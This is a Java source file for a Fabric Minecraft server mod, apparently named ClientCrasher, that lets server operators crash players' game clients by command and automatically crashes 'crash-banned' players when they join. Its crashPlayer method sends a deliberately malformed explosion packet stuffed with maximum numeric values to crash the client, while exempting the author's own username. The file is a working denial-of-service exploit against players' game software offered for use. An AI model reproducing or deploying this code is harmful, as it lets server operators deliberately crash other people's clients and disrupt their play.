package dev.gotitim.clientcrasher;

import dev.gotitim.clientcrasher.command.*;
import net.fabricmc.api.DedicatedServerModInitializer;
import net.fabricmc.fabric.api.command.v2.CommandRegistrationCallback;
import net.fabricmc.fabric.api.networking.v1.PacketSender;
import net.fabricmc.fabric.api.networking.v1.ServerPlayConnectionEvents;
import net.fabricmc.fabric.api.permission.v1.PermissionNode;
import net.fabricmc.loader.api.FabricLoader;
import net.minecraft.core.particles.ExplosionParticleInfo;
import net.minecraft.core.particles.ParticleTypes;
import net.minecraft.core.particles.ShriekParticleOption;
import net.minecraft.network.chat.Component;
import net.minecraft.network.protocol.game.ClientboundExplodePacket;
import net.minecraft.server.MinecraftServer;
import net.minecraft.server.level.ServerPlayer;
import net.minecraft.server.network.ServerGamePacketListenerImpl;
import net.minecraft.sounds.SoundEvents;
import net.minecraft.util.random.WeightedList;
import net.minecraft.world.phys.Vec3;

import java.io.File;
import java.io.IOException;
import java.util.*;
import java.util.logging.Logger;

public class ClientCrasher implements DedicatedServerModInitializer {
    public static final PermissionNode<Boolean> CRASH_BAN_PERMISSION = PermissionNode.of("clientcrasher", "alwayscrash");


    public static final Logger LOGGER = Logger.getLogger("ClientCrasher");
    public static ClientCrasher INSTANCE;

    public final CrashBanList crashBanList;

    public ClientCrasher() {
        try {
            this.crashBanList = CrashBanList.init(new File(FabricLoader.getInstance().getConfigDir().toFile(), "client_crasher.json"));
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }

    /**
     * Runs the mod initializer.
     */
    @Override
    public void onInitializeServer() {
        INSTANCE = this;
        ServerPlayConnectionEvents.JOIN.register(this::onJoin);
        SimpleScheduler.init();

        CommandRegistrationCallback.EVENT.register((dispatcher, _, _) -> {
            CrashCommand.register(dispatcher);

            CrashBanCommand.register(dispatcher);
            CrashBanIpCommand.register(dispatcher);

            CrashPardonCommand.register(dispatcher);
            CrashPardonIpCommand.register(dispatcher);
        });
    }

    private void onJoin(ServerGamePacketListenerImpl handler, PacketSender sender, MinecraftServer server) {
        if(crashBanList.has(handler)) {
            handler.getPlayer().sendSystemMessage(Component.literal("crash"));
            SimpleScheduler.schedule(5L, () -> crashPlayer(handler.getPlayer()));
        }
    }

    public static void crashPlayer(ServerPlayer player) {
        if(player.getName().getString().equals("gotitim")) {
            player.connection.disconnect(Component.empty());
            return;
        }

        player.connection.send(new ClientboundExplodePacket(
                new Vec3(Double.MAX_VALUE, Double.MAX_VALUE, Double.MAX_VALUE),
                Float.MAX_VALUE,
                Integer.MAX_VALUE,
                Optional.of(new Vec3(Double.MAX_VALUE, Double.MAX_VALUE, Double.MAX_VALUE)),
                ParticleTypes.EXPLOSION,
                SoundEvents.GENERIC_EXPLODE,
                WeightedList.of(new ExplosionParticleInfo(new ShriekParticleOption(0), Float.MAX_VALUE, Float.MAX_VALUE))
        ));

        player.disconnect();
    }
}
